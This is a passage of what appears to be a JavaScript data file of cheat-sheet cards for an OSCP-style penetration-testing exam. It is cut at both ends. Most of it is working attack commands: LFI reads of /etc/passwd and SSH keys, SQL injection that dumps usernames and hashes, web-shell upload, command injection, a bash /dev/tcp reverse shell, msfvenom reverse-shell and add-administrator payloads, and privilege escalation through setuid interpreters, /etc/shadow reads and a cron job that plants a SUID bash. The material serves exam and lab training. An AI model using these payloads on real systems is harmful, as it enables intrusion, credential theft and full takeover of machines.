# admin / password
whatweb -a 1 http://<ip>:<port>/
curl -s http://<ip>:<port>/ | grep -iE 'generator|powered by|version'`,
    alive: "A named CMS (RiteCMS, WordPress, Umbraco, DNN, Joomla) and a login that accepts a default pair. That output is the finding. A named CMS and a default login that works. Stay in the admin panel and look for upload or template edit before any CVE.",
    dead: "A custom page with no version and no login. Do not searchsploit 'Apache'. That is not a finding. No product name and no login. Do not searchsploit Apache. Move to one parameter on the page you can see.",
    next: "If you are in an admin panel, look for upload, template edit, or plugin install before you hunt a CVE.",
  },
  {
    id: "web-lfi",
    section: "Web",
    title: "LFI and traversal",
    look: "A parameter that names a file: page, file, view, template, path, doc. Changing it changes the body. A finding is root:x:0:0, a [fonts] section from win.ini, or base64 that decodes to PHP. The same HTML every time, or a generic 404, is noise. One encoding trick is enough. Do not spend an hour on filters you have not confirmed, and do not read a key until passwd or win.ini is real.",
    cmd: `# Linux targets
curl -s 'http://<ip>/index.php?page=../../../../etc/passwd'
# Windows
curl -s 'http://<ip>/index.php?page=../../../../windows/win.ini'
# PHP wrappers, only if you already proved file read
curl -s 'http://<ip>/index.php?page=php://filter/convert.base64-encode/resource=index.php'
# once that file is real, the same parameter, one key
# ../../../../home/<user>/.ssh/id_rsa
# ../../../../home/<user>/.ssh/id_ecdsa
# SSH may be on 2222. A passphrase is ssh2john, not a guess.`,
    alive: "root:x:0:0: or a [fonts] section from win.ini, or a base64 blob that decodes to PHP. That output is the finding. passwd, win.ini, or PHP source. Read configs and one SSH key with the same parameter. A passphrase is ssh2john, not a guess.",
    dead: "The same HTML every time, or a generic 404. One encoding trick is enough. Do not spend an hour on filters you have not confirmed. That is not a finding. The body never changes, or it is a generic 404. Do not dig encodings. Leave the parameter.",
    next: "Read source, configs, and SSH keys. A key still needs the passphrase check (SSH card).",
  },
  {
    id: "web-sqli",
    section: "Web",
    title: "SQLi 1 — prove it",
    look: "A parameter that changes a database result: id, user, search, category. An error, a boolean change, or a time delay. A finding is a SQL error, a page that differs between AND 1=1 and AND 1=2, or a SLEEP that actually delays. Identical pages and no delay are noise. That parameter is not injectable. Do not start sqlmap. On this exam sqlmap is not the method.",
    cmd: `# error or boolean
curl -s 'http://<ip>/item.php?id=1' 
curl -s "http://<ip>/item.php?id=1'"
curl -s "http://<ip>/item.php?id=1 AND 1=1"
curl -s "http://<ip>/item.php?id=1 AND 1=2"
# time, only if boolean is unclear
curl -s "http://<ip>/item.php?id=1 AND SLEEP(3)"`,
    alive: "SQL syntax error, or the page differs between 1=1 and 1=2, or SLEEP actually delays. That output is the finding. An error, a true/false change, or a real delay. Go to UNION if you can see rows, boolean if the page only changes, time if the body stays the same.",
    dead: "Identical pages and no delay. It is not injectable. Do not start sqlmap. On this exam sqlmap is a banned automatic tool. That is not a finding. The pages match and nothing sleeps. Do not run sqlmap to be sure. Leave the parameter.",
    next: "Same page with no error and no delay: the parameter is dead. Quote error or a true/false change: SQLi 2 if you can see output, SQLi 3 if the page only changes, SQLi 4 if the page stays the same and time moves. One password that logs you in is enough. Do not dump the whole database.",
  },
  {
    id: "web-sqli-union",
    section: "Web",
    title: "SQLi 2 — UNION",
    look: "You proved the parameter, and the page shows query results (a product name, a username, a row). UNION adds your SELECT onto that result. You need the same number of columns, and you need one column that is actually printed. A finding is an ORDER BY that stops at a column count, a number from UNION SELECT that appears in the HTML, then a user:hash from group_concat. Every ORDER BY erroring, or a right column count with no reflected number, is noise. Do not keep adding columns past 8. Fall back to boolean.",
    cmd: `# raise the number until the page errors. The last number that still works is the column count.
curl -s "http://<ip>/item.php?id=1' ORDER BY 1-- -"
curl -s "http://<ip>/item.php?id=1' ORDER BY 2-- -"
curl -s "http://<ip>/item.php?id=1' ORDER BY 3-- -"
# three columns in this example. A number you sent that appears in the HTML is the column you write into.
curl -s "http://<ip>/item.php?id=1' UNION SELECT 1,2,3-- -"
# MySQL. Put the dump in the column that reflected (here, column 2).
curl -s "http://<ip>/item.php?id=1' UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata-- -"
curl -s "http://<ip>/item.php?id=1' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema='appdb'-- -"
curl -s "http://<ip>/item.php?id=1' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -"
curl -s "http://<ip>/item.php?id=1' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM appdb.users-- -"`,
    alive: "ORDER BY 3 works and ORDER BY 4 errors. A number from UNION SELECT is visible in the page. group_concat then prints a database, a table, and a user:hash. That output is the finding. ORDER BY 3 works, ORDER BY 4 errors, a number is visible, and group_concat prints a user and a hash. Take the hash to Passwords.",
    dead: "Every ORDER BY errors, UNION is stripped, or the column count is right but no number is reflected. Fall back to SQLi 3. Do not keep adding columns past 8. That is not a finding. UNION is stripped or nothing you sent is reflected. Do not add more columns. Switch to the boolean card once.",
    next: "The hash goes to the Passwords section. If the clear password is already there, log in and stop. MSSQL uses information_schema the same way, and the comment is -- with a space. Oracle is not this syntax. SQLi 5 names the engine.",
  },
  {
    id: "web-sqli-bool",
    section: "Web",
    title: "SQLi 3 — boolean",
    look: "No useful error and nothing from UNION, but AND 1=1 returns the row and AND 1=2 does not. You ask yes/no questions. True looks like the original page. False looks empty or different. A finding is a length or a letter where the true page and the false page are different, the way AND 1=1 and AND 1=2 already were. If 1=1 and 1=2 look the same, there is no boolean. That is noise. Do not walk the alphabet. Go to time once.",
    cmd: `# baseline you already proved
curl -s "http://<ip>/item.php?id=1 AND 1=1"
curl -s "http://<ip>/item.php?id=1 AND 1=2"
# how long is the current database name. Raise the number until the true page returns.
curl -s "http://<ip>/item.php?id=1 AND length(database())=1"
curl -s "http://<ip>/item.php?id=1 AND length(database())=7"
# first character. substring(value, start, length). Start is 1, not 0. Walk a-z, 0-9, underscore.
curl -s "http://<ip>/item.php?id=1 AND substring(database(),1,1)='a'"
curl -s "http://<ip>/item.php?id=1 AND substring(database(),1,1)='h'"
# check the whole guess
curl -s "http://<ip>/item.php?id=1 AND substring(database(),1,7)='hacking'"
# or a pattern, which is faster than one letter when you have a guess
curl -s "http://<ip>/item.php?id=1 AND database() LIKE '%ack%'"`,
    alive: "length 6 is the false page and length 7 is the true page. One letter returns the true page and the neighbours do not. LIKE '%ack%' matches. That output is the finding. One length is the true page and the neighbour is not, or LIKE matches. Extract one password, then stop.",
    dead: "1=1 and 1=2 look the same. There is no boolean. Go to SQLi 4 once. If time is also flat, the parameter is dead. That is not a finding. 1=1 and 1=2 look the same. Do not keep sending letters. One time test, and if that is flat the parameter is dead.",
    next: "Same questions against a column once you know the table: substring((SELECT password FROM users LIMIT 1),1,1)='a'. Stop when you have one password. LIKE patterns: %text% is anywhere, text% is the start, %text is the end, _ is one unknown character.",
  },
  {
    id: "web-sqli-time",
    section: "Web",
    title: "SQLi 4 — time",
    look: "The page body never changes, so boolean has nothing to compare. A true condition sleeps. A false one does not. Time the normal request first, or a slow app will look injectable. A finding is 1=1 taking about three seconds more than 1=2, and the same gap on a true length or character. Both requests taking the same time is noise. One sleep that never repeats is a slow page, not a bug. Do not run sqlmap to be sure.",
    cmd: `# MySQL. True sleeps 3 seconds. False returns immediately.
curl -s -o /dev/null -w '%{time_total}\\n' "http://<ip>/item.php?id=1 AND IF(1=1,SLEEP(3),0)"
curl -s -o /dev/null -w '%{time_total}\\n' "http://<ip>/item.php?id=1 AND IF(1=2,SLEEP(3),0)"
# then a real question. length, then one character, same as SQLi 3.
curl -s -o /dev/null -w '%{time_total}\\n' "http://<ip>/item.php?id=1 AND IF(length(database())=7,SLEEP(3),0)"
curl -s -o /dev/null -w '%{time_total}\\n' "http://<ip>/item.php?id=1 AND IF(substring(database(),1,1)='h',SLEEP(3),0)"
# MSSQL, if the engine is SQL Server
curl -s -o /dev/null -w '%{time_total}\\n' "http://<ip>/item.php?id=1; WAITFOR DELAY '0:0:3'--"`,
    alive: "1=1 takes about 3 seconds more than 1=2. The length or the character that is right sleeps. The one that is wrong does not. That output is the finding. The true condition sleeps and the false one does not. Ask one character at a time until you have a password, then stop.",
    dead: "Both requests take the same time. One sleep that never repeats is a slow page, not a bug. Stop. Do not run sqlmap to 'be sure'. That is not a finding. Both times match. Do not call a single slow response a bug, and do not start sqlmap.",
    next: "Ask the same substring questions you would in SQLi 3, one character at a time. Postgres uses pg_sleep(3). Oracle uses dbms_pipe.receive_message(('a'),3). If you do not know the engine, SQLi 5.",
  },
  {
    id: "web-sqli-engine",
    section: "Web",
    title: "SQLi 5 — which engine",
    look: "The error text or @@version tells you MySQL, MSSQL, Postgres, or Oracle. Comments, concatenation, and stacked queries are not the same. A payload from the wrong engine looks like a dead parameter. A finding is an error or @@version or version() that names the product, or a comment style that works for that product and fails for the other. No error and no version is noise. Keep MySQL forms for one pass, try WAITFOR once, then leave the parameter. Do not fire every engine.",
    cmd: `# comment that cuts off the rest of the query
# MySQL:      -- -     or #
# MSSQL:      --
# Postgres:   --
# Oracle:     --
# version, inside the column UNION can print
# MySQL / MSSQL:  @@version
# Postgres:       version()
# Oracle:         banner FROM v$version
# stacked query (the second statement runs; its rows often do not come back)
# MSSQL and Postgres:  '; <second statement>--
# MySQL through PHP usually cannot stack. A semicolon there is dead.
# join two strings
# Oracle / Postgres:  'a'||'b'
# MSSQL:              'a'+'b'
# MySQL:              CONCAT('a','b')`,
    alive: "The error names the product, or @@version / version() prints it. A MySQL -- - works and a bare -- does not, or the other way around. That output is the finding. The product name, or one comment style that works. Go back to UNION, boolean, or time with that syntax only.",
    dead: "You have no error and no version. Keep the MySQL forms (SLEEP, substring, -- -) for one pass. If those are dead, try WAITFOR once for MSSQL. Then leave the parameter. That is not a finding. You still cannot name the engine after the MySQL pass and one WAITFOR. Leave the parameter. Do not try Oracle syntax on a hunch.",
    next: "Back to SQLi 2, 3, or 4 with the matching comment and the matching sleep. Out-of-band DNS needs a name you control and is not the exam path. Burp Collaborator is Burp Pro, which you do not have.",
  },
  {
    id: "web-sqli-login",
    section: "Web",
    title: "SQLi 6 — login form",
    look: "A username box, not an id in the URL. Same proof as SQLi 1: a true condition logs in or changes the error, a false one does not. One quote with no comparison proves nothing. A finding is a true payload that gets a session while the false payload stays on the error. Both invalid is noise. Both logging you in is a broken form, not a database. A single quote with no comparison proves nothing. Do not dig a UNION on a form that already logged you in unless the session is useless.",
    cmd: `# true, then false. Both, or you cannot trust the login.
admin' OR '1'='1'-- -
admin' AND '1'='2'-- -
# numeric style, if the quotes are already around the value
' OR 1=1-- -
' OR 1=2-- -`,
    alive: "The true payload gets a session or a different page. The false payload stays on the login error. That output is the finding. The true payload changes the page and the false one does not. You are that user. Look for upload or a password in the session.",
    dead: "Both say invalid, or both log you in. The second case is a broken form, not a database. Stop. That is not a finding. Both fail, or both succeed. Stop. Do not treat a broken form as SQL.",
    next: "You are that user. Look for upload, admin, or a password in the session. Do not pivot into a UNION on a form that already authenticated you unless the session is useless.",
  },
  {
    id: "web-upload",
    section: "Web",
    title: "File upload",
    look: "An authenticated upload that lands in a web-accessible folder. The extension and the Content-Type are the checks. The path of the uploaded file is the shell. A finding is a response body that is command output or whoami, not the source of your file. A stored file that the server downloads as an attachment, or a file renamed outside the web root, is noise. Do not build a reverse shell until the upload executes.",
    cmd: `# after a normal login to the product
# upload a tiny php or aspx that prints the user
# if the form rejects that extension, one bypass: a double extension, or the content-type the form accepts
# then request the URL the app returns
curl -s http://<ip>/uploads/test.php
curl -s -F 'file=@shell.php' -b 'session=<cookie>' http://<ip>/upload
curl -s http://<ip>/uploads/shell.php`,
    alive: "The response body is the command output, or whoami, not the source code of your file. That output is the finding. The body is command output. Catch it with Penelope. Stay on that URL.",
    dead: "The file is stored but the server downloads it as an attachment, or it is renamed outside the web root. That is not a finding. The file is stored and not executed. Do not keep renaming extensions. Move on.",
    next: "Catch it with Penelope (Shells). Do not build a reverse shell until the upload executes.",
  },
  {
    id: "web-cmdi",
    section: "Web",
    title: "Command injection",
    look: "A field that obviously runs a command: ping, traceroute, filename passed to a converter, backup name. A finding is uid= or a Windows username under the ping output. The app saying invalid IP, with your extra characters never running, is noise. Do not swap in a reverse shell until id or whoami has already printed.",
    cmd: `# prove it with something visible
ping 127.0.0.1; id
# or
127.0.0.1 | whoami
curl -s 'http://<ip>/ping?host=127.0.0.1;id'`,
    alive: "uid= or a Windows username under the ping output. That output is the finding. uid= or a username in the response. Replace the test with one Penelope callback, then stop.",
    dead: "The app says invalid IP and your extra characters never run. Stop. That is not a finding. The app rejects the extra characters. Do not try ten separators.",
    next: "Replace the test with a Penelope reverse shell only after id works.",
  },
  {
    id: "web-ssti",
    section: "Web",
    title: "SSTI",
    look: "A field that reflects your input into a template: names, emails, previews. {{7*7}} becoming 49 is the proof. A finding is the page showing 49, not the braces. Braces that come back unchanged, or that are stripped, are XSS or nothing, not SSTI. Do not spray every payload. The one marker that returns 49 names the engine.",
    cmd: `# send, in a reflected field
{{7*7}}
\${7*7}
#{7*7}
curl -s --data-urlencode 'name={{7*7}}' http://<ip>/page`,
    alive: "The page shows 49, not the braces. That output is the finding. 49, not the braces you sent. Identify that one engine, then one command payload for it.",
    dead: "The braces come back unchanged or are stripped. It is XSS or nothing, not SSTI. That is not a finding. The braces come back or disappear. Do not call it SSTI. Leave the field.",
    next: "Identify the engine from the payload that worked, then command execution for that engine. Do not spray every payload.",
  },
  {
    id: "web-cms",
    section: "Web",
    title: "CMS",
    look: "WordPress, Joomla, Drupal, Umbraco, DNN, RiteCMS. Name it before you hunt a CVE. The check is that product's default login, then the one action that product allows once you are in. A finding is a version plus an admin login, or a plugin with a known issue you can reach without auth. Scanner noise about headers, with no users, no version, and no login, is noise. Treat it as a normal site. Do not searchsploit the web server.",
    cmd: `# Name it. Footer, generator, readme, or the admin page title.
wpscan --url http://<ip> --enumerate u,p
droopescan scan joomla -u http://<ip>
# RiteCMS: find the admin path, often /cms/admin.php. One default pair. Then the upload bypass for that version.
# DNN: admin login, then an aspx upload into a folder the site executes.
# Umbraco: the authenticated bug only after a password. If the IP is the IIS default page, add the FQDN and request that name.`,
    alive: "A version plus an admin login, or a plugin with a known issue you can reach without auth. That output is the finding. An admin login or one reachable plugin bug. If you are in, use the upload card. If a parameter names a file, use LFI.",
    dead: "Scanner noise about headers and no users, no version, no login. Treat it as a normal site. That is not a finding. Headers and no users, no version, no login. Do not dig the scanner output. Treat it as a normal site.",
    next: "You are in: the upload card. A parameter names a file: the LFI card. Do not searchsploit the web server.",
  },
  {
    id: "web-xss",
    section: "Web",
    title: "XSS",
    look: "Your HTML comes back unencoded. On OSCP this matters when it steals a session or gets stored in an admin page. Reflected alert boxes alone rarely score. A finding is the browser running your HTML on a page an admin, or your own higher session, will load. Encoded text, or a page only you can see, is noise. An alert box alone rarely scores. Do not build a cookie stealer when there is no other user.",
    cmd: `# prove reflection first
<script>alert(1)</script>
<img src=x onerror=alert(1)>
curl -s 'http://<ip>/search?q=<script>alert(1)</script>'`,
    alive: "The browser runs it, and an admin or your own higher session will load that page. That output is the finding. The browser runs it on a page a privileged user opens. Steal that session or stop.",
    dead: "Encoded as text, or only you can see it. Skip. That is not a finding. The input is encoded, or only you see it. Skip. Do not spend the hour on XSS.",
    next: "Session cookie or a stored payload on a page a privileged user opens. If there is no other user, XSS is a dead end.",
  },
  {
    id: "sh-penelope",
    section: "Shells",
    title: "Penelope listener",
    look: "Use Penelope instead of plain nc when you want the upgrade, upload, and download without a second tool. A finding is a Penelope session and a prompt. Listener up with nothing connecting is noise: the command never ran, or LHOST is wrong. Do not fire a second payload until you have fixed the address and confirmed the port is listening.",
    cmd: `# Kali. -p is the port. Without it, Penelope listens on 4444.
# -O keeps the exam modules off: no meterpreter, no automatic privesc.
penelope -O -p 443
python3 ~/tools/penelope/penelope.py -O -p 443

# on the target, after you know a command runs
bash -c 'bash -i >& /dev/tcp/<KALI>/443 0>&1'
ss -ltnp | grep <port>`,
    alive: "Penelope prints a session and a prompt. The shell survives a directory change and you can use its download/upload menu. That output is the finding. A session that survives a directory change. id or whoami before any privesc. Do not open another listener.",
    dead: "Listener up, nothing connects. The command never ran, or LHOST is your VPN IP written wrong. That is not a finding. Nothing connects. Check LHOST and that Penelope is on the port the payload uses. Do not blame the exploit.",
    next: "The Listener card on this page starts Penelope and can type the menu for you. Copy the line if you want it in your own terminal. id or whoami before any privesc.",
  },
  {
    id: "sh-penelope-sheet",
    section: "Shells",
    title: "Penelope cheat sheet",
    look: "The listener is already up. F12 leaves the shell and opens the menu. upload and download are menu commands. Typed in the target shell, bash says they do not exist. A finding is F12 showing the menu, sessions listing the host, and download writing the file on Kali. upload: command not found means you are still in the target shell. That is noise. Press F12. A payload aimed at 443 while Penelope is on 4444 is noise. Do not debug the target.",
    cmd: `# START
penelope -O -p 443
# more than one port
penelope -O -p 443,80
# only the VPN interface
penelope -O -i tun0 -p 443
# they are listening. You connect. This is a bind shell, not a reverse shell.
penelope -O -c <target> -p 4444

# KEYS. The session banner prints the right one.
# F12       PTY shell -> menu
# Ctrl+C    raw shell -> menu. In the menu this does not kill Penelope.
# Ctrl+D    exit the menu

# MENU
sessions
interact 1
upload /home/kali/linpeas.sh /tmp/linpeas.sh
download /root/proof.txt /home/kali/exam/loot/proof.txt
upgrade
spawn
payloads
listeners
portfwd
kill 1
help upload
# payloads prints a callback aimed at the listener you opened. Copy that line.
# portfwd is one port through this session. A subnet is still the Tunneling tab.`,
    alive: "F12 shows the menu, sessions lists the host, and download writes proof.txt on Kali. That output is the finding. The menu lists the session and the file lands on Kali. id, then the OS page.",
    dead: "upload: command not found. You are still in the target shell. F12, then upload. Or nothing arrived: the payload used 443 and Penelope is still on 4444. That is not a finding. The shell says upload is not a command, or the ports do not match. Do not retype the payload until the listener port is the one you aimed at.",
    next: "id, then the Linux or Windows page. A meterpreter payload will never show up here.",
  },
  {
    id: "sh-tty",
    section: "Shells",
    title: "TTY upgrade",
    look: "A dumb shell: no tab complete, sudo fails with 'no tty', Ctrl-C kills it. Penelope usually does this for you. If you are on nc, upgrade by hand. A finding is clear, arrow keys, and sudo -l able to ask for a password without dying. python3 missing is noise for this upgrade, not a dead shell. Try script, or stay on Penelope. Do not start privesc in a shell that Ctrl-C kills.",
    cmd: `python3 -c 'import pty;pty.spawn("/bin/bash")'
# then Ctrl-Z
stty raw -echo; fg
export TERM=xterm
script -q /dev/null -c bash`,
    alive: "Clear works, arrow keys work, sudo -l can ask for a password without dying. That output is the finding. The terminal works and sudo -l can prompt. Then sudo -l on Linux, or whoami /priv on Windows.",
    dead: "python3 is missing. Try script /dev/null -c bash or stay on Penelope. That is not a finding. python3 is missing, so this upgrade failed. Do not keep retrying the same python line. Use Penelope or script.",
    next: "sudo -l on Linux. whoami /priv on Windows.",
  },
  {
    id: "sh-msfvenom",
    section: "Shells",
    title: "Payload formats",
    look: "Match the OS and the file type the app will execute. x64 Windows gets an x64 payload. A .exe named like the real service binary is for service hijack, not for a PHP upload. A finding is file saying ELF 64-bit or PE32+, tens of kilobytes or more. A 441-byte file is the download page, not a payload. GLIBC errors on a binary you compiled yourself are the Compile cards, not a dead listener. Do not execute until file and the size look right.",
    cmd: `# Linux elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f elf -o shell.elf
# Windows exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f exe -o shell.exe
# MSI only for AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f msi -o setup.msi
# add a user, no listener needed
msfvenom -p windows/x64/exec CMD='net localgroup administrators <you> /add' -f exe -o addadmin.exe
file shell.elf shell.exe
ls -l shell.elf shell.exe`,
    alive: "file says ELF 64-bit or PE32+ and the size is tens of KB or more, not a few hundred bytes. That output is the finding. The right arch and a real size. Transfer it, with Penelope already listening. Meterpreter will not talk to Penelope.",
    dead: "A 441 byte file, or GLIBC errors on a payload you compiled yourself on a newer Kali. See Compile. That is not a finding. 441 bytes, or the wrong arch. Do not run it and do not call the exploit broken.",
    next: "Or open Builder and pick the architecture and file type. Transfer with the next cards. Start Penelope before you execute. Meterpreter will not talk to Penelope.",
  },
  {
    id: "sh-xfer-lin",
    section: "Shells",
    title: "Transfer to Linux",
    look: "Which client exists: curl, wget, python, or base64 if nothing else. A finding is the same size on Kali and on the target, and file does not say HTML. A few hundred bytes starting with <html is noise. The URL is wrong. Do not chmod +x an error page, and do not put 127.0.0.1 in the URL.",
    cmd: `# Kali
python3 -m http.server 80
# target
curl -o /tmp/linpeas.sh http://<KALI>/linpeas.sh
wget http://<KALI>/linpeas.sh -O /tmp/linpeas.sh
file /tmp/linpeas.sh
ls -l /tmp/linpeas.sh`,
    alive: "The file size on the target matches Kali (ls -l both sides). That output is the finding. Sizes match. chmod +x only for a binary you are about to run. Read scripts before you pipe them to bash.",
    dead: "HTML error page saved as the script. head the file. If it starts with <html, the URL is wrong. That is not a finding. head shows <html. Do not execute it. Fix the URL.",
    next: "The Transfer card fills in your tun0 address. Do not put 127.0.0.1 in the URL. chmod +x only for binaries. Read scripts before you pipe them to bash.",
  },
  {
    id: "sh-xfer-win",
    section: "Shells",
    title: "Transfer to Windows",
    look: "certutil or PowerShell IWR. Check the size. GodPotato and PrintSpoofer are megabyte-scale, not 441 bytes. A finding is a size that matches Kali, and file on Kali said PE32+. A few hundred bytes, and the system cannot execute the specified program, is an HTML download. That is noise. Do not debug GodPotato.",
    cmd: `certutil -urlcache -split -f http://<KALI>/tool.exe C:\\Users\\Public\\tool.exe
powershell -c "IWR http://<KALI>/tool.exe -OutFile C:\\Users\\Public\\tool.exe"
dir C:\\Users\\Public\\tool.exe
certutil -hashfile C:\\Users\\Public\\tool.exe MD5`,
    alive: "Size matches the Kali file. file on Kali said PE32+. That output is the finding. Size matches and the Kali file is PE32+. Run it from a directory you can write.",
    dead: "The system cannot execute the specified program, and dir shows a few hundred bytes. You downloaded a GitHub HTML page. That is not a finding. dir shows a few hundred bytes. You downloaded a web page. Do not run it.",
    next: "The Transfer card fills in your tun0 address and this file. Run it from C:\\Users\\Public, not a path you cannot write.",
  },
  {
    id: "lin-order",
    section: "Linux",
    title: "Order",
    look: "sudo, SUID, capabilities, cron, credentials, groups. Kernel and sudo CVEs only after those are clean. A finding is a NOPASSWD line, a SUID file outside the standard set, cap_setuid, or a cron script you can write. A sudo password prompt, stock SUID, empty getcap, and default run-parts lines are noise. Do not open linux-exploit-suggester yet.",
    cmd: `id; whoami; hostname; uname -a
sudo -l
sudo --version
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
ls -la /etc/cron* /var/spool/cron 2>/dev/null
ss -tlnp || netstat -tlnp`,
    alive: "Any NOPASSWD line, a SUID file outside the standard set, cap_setuid, or a cron script you can write. That output is the finding. The first alive misconfig. Work that card. Do not skip ahead to the kernel.",
    dead: "sudo asks for a password you do not have, SUID is only passwd/sudo/su, getcap is empty, crontab is the default run-parts lines. That is not a finding. sudo wants a password you do not have, SUID is only the stock tools, caps are empty, cron is stock. Baron and the kernel come after this list, not instead of it.",
    next: "Work the first alive item. Do not open linux-exploit-suggester yet.",
  },
  {
    id: "lin-sudo",
    section: "Linux",
    title: "sudo -l",
    look: "NOPASSWD, or env_keep / SETENV for LD_PRELOAD and LD_LIBRARY_PATH. A password prompt means you cannot use sudo until you know the password. A finding is NOPASSWD on a command, or env_keep for LD_PRELOAD or LD_LIBRARY_PATH. A password prompt is noise for sudoers until you know the password. It does not mean sudo is patched. Baron does not need a sudoers entry, but it is still not this card.",
    cmd: `sudo -l
sudo --version`,
    alive: `(root) NOPASSWD: /usr/bin/find
env_keep+=LD_PRELOAD
env_keep+=LD_LIBRARY_PATH
# That output is the finding. NOPASSWD or env_keep. The named-binary card or the LD cards. Stay on that line.`,
    dead: `[sudo] password for user:
Sorry, try again.
# That is not a finding. sudo asks for a password and then says sorry. Leave sudoers. Continue the list. Do not start Baron because -l failed.`,
    next: "NOPASSWD binary with no pinned arguments: the Named binary card has the one-liner. env_keep: the LD cards. Password prompt: leave sudoers and continue the list. Baron Samedit does not care that sudo -l asked for a password. It is the version cards after groups, and only if this list is clean.",
  },
  {
    id: "lin-suid",
    section: "Linux",
    title: "SUID",
    look: "A root-owned file with the setuid bit that is not a normal system tool. Custom paths (/opt, /usr/local, /home) are the interesting ones. A finding is a root-owned setuid file under /opt, /usr/local, or /home, or a known name such as find, vim, nmap, or bash outside the stock set. passwd, sudo, su, mount, and the usual helpers are noise. Do not read GTFOBins for twenty tools.",
    cmd: `find / -perm -4000 -type f 2>/dev/null
ls -la <path>
file <path>`,
    alive: `/opt/backup/agent
/usr/local/bin/custom
# That output is the finding. A custom path. Run it with -h, strings, or the one GTFOBins line for that name. If strace shows a missing library, that is the shared-object card.`,
    dead: `Only /usr/bin/passwd, sudo, su, chfn, newgrp, mount, umount, fusermount, and snap helpers.
# That is not a finding. Only the stock setuid tools. Skip SUID. Do not treat passwd as a bug.`,
    next: "Standard list: skip SUID. Custom binary: run it with -h, strings, and ltrace, or check GTFOBins if the name is known (find, vim, nmap, bash). If strace shows it opening a library that does not exist, that is the SUID shared object card, not LD_PRELOAD.",
  },
  {
    id: "lin-caps",
    section: "Linux",
    title: "Capabilities",
    look: "cap_setuid on an interpreter, or cap_dac_override / cap_dac_read_search on something that reads files. A finding is cap_setuid on python, perl, ruby, or php, or cap_dac_read_search that can read a file. Empty output, or only ping and mtr, is noise. cap_dac_read_search prints hashes. It is not a shell by itself. Do not keep walking getcap.",
    cmd: `getcap -r / 2>/dev/null
# cap_setuid on an interpreter
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
ruby -e 'Process::Sys.setuid(0); exec "/bin/bash"'
php -r 'posix_setuid(0); system("/bin/bash");'
# cap_dac_read_search. This reads a file. It is not a shell.
python3 -c 'print(open("/etc/shadow").read())'`,
    alive: `/usr/bin/python3 cap_setuid=ep
# That output is the finding. cap_setuid on an interpreter. One setuid(0) line, then a root shell. Stop.`,
    dead: "Empty output, or only common ping/mtr capabilities. That is not a finding. No capabilities, or only ping. Do not dig getcap further.",
    next: "python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")' when cap_setuid is really on python.",
  },
  {
    id: "lin-cron",
    section: "Linux",
    title: "Cron",
    look: "Identify: a root crontab line runs a script you can write, or pspy shows root running tar with a bare * in a directory you can write. Stock run-parts lines are not this path. A finding is a root crontab line running a script you can write, or pspy showing root tar with a bare star in a directory you can write, then a SUID bash after the job runs. Stock run-parts lines are noise. Do not stare for twenty minutes if the schedule is monthly.",
    cmd: `# 1. Identify
cat /etc/crontab
ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily
ls -la /opt/scripts/backup.sh
./pspy64
# 2. Writable script. One line, then wait for the next run.
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > /opt/scripts/backup.sh
# 3. After the job runs
ls -la /tmp/rootbash
/tmp/rootbash -p
id`,
    alive: `* * * * * root /opt/scripts/backup.sh
-rwxrwxrwx you you /opt/scripts/backup.sh
-rwsr-xr-x root root /tmp/rootbash
uid=0(root)
# That output is the finding. A writable root script or a SUID rootbash after the job. Run it with -p. Stay for one cycle only.`,
    dead: "Only the stock run-parts lines, and ls of those directories is not writable. /usr/sbin/anacron missing is normal. That is not a finding. Only stock run-parts, and those directories are not writable. Do not plant files and hope.",
    next: "Overwrite the script, or for a tar wildcard plant a checkpoint file. Wait one cycle. Do not stare for twenty minutes if the schedule is monthly.",
  },
  {
    id: "lin-ldpreload",
    section: "Linux",
    title: "LD_PRELOAD",
    look: "sudo -l keeps LD_PRELOAD (env_keep or SETENV) and you may run a command as root. The library is loaded into that root process. This is not 'I can edit the system library'. A finding is env_keep+=LD_PRELOAD and the allowed command starting as root. env_reset with no keep is noise. sudo strips the variable. A SUID binary you run without sudo also ignores LD_*. That is noise for this card. Do not edit a library in /usr/lib.",
    cmd: `# confirm
sudo -l | grep -i ld_preload
# compile a shared object that spawns a shell in a constructor
gcc -fPIC -shared -nostartfiles -o /tmp/p.so p.c
sudo LD_PRELOAD=/tmp/p.so <allowed-command>`,
    alive: "sudo -l lists env_keep+=LD_PRELOAD and the allowed command starts. That output is the finding. sudo -l keeps LD_PRELOAD and the command starts. If whoami is root, stop. If it crashes, shrink the constructor. Do not switch cards yet.",
    dead: "env_reset with no keep. sudo strips LD_PRELOAD. Also dead on a SUID binary you run without sudo: the linker ignores LD_* when AT_SECURE is set. That is not a finding. env_reset, or you are not going through sudo. Do not keep exporting LD_PRELOAD.",
    next: "If the constructor runs, you get a root shell. If the program expects symbols and crashes, unsetenv LD_PRELOAD inside the constructor and keep it small. The Scripts section has ld_preload_check.py.",
  },
  {
    id: "lin-ldpath",
    section: "Linux",
    title: "LD_LIBRARY_PATH",
    look: "Same idea as LD_PRELOAD, but you must match a real library name from ldd. You are not editing the file in /usr/lib. You are telling the dynamic linker to look in your directory first, and sudo is allowing that variable through. A finding is env_keep for LD_LIBRARY_PATH, ldd showing a real .so, and then whoami as root. No env_keep is noise. ldd saying not a dynamic executable is noise. An empty planted file that says file too short is a bad hijack, not sudo blocking you. Do not keep renaming random libraries.",
    cmd: `sudo -l | grep -i ld_library
ldd /usr/bin/<allowed>
# hijack a name ldd prints, for example libselinux.so.1
gcc -shared -fPIC -o /tmp/libselinux.so.1 hijack.c
sudo LD_LIBRARY_PATH=/tmp <allowed>`,
    alive: "ldd shows a normal .so (not a static binary) and env_keep lists LD_LIBRARY_PATH. After it works, whoami is root. That output is the finding. A dynamic binary, the variable kept, and a root shell. Stay on that library name.",
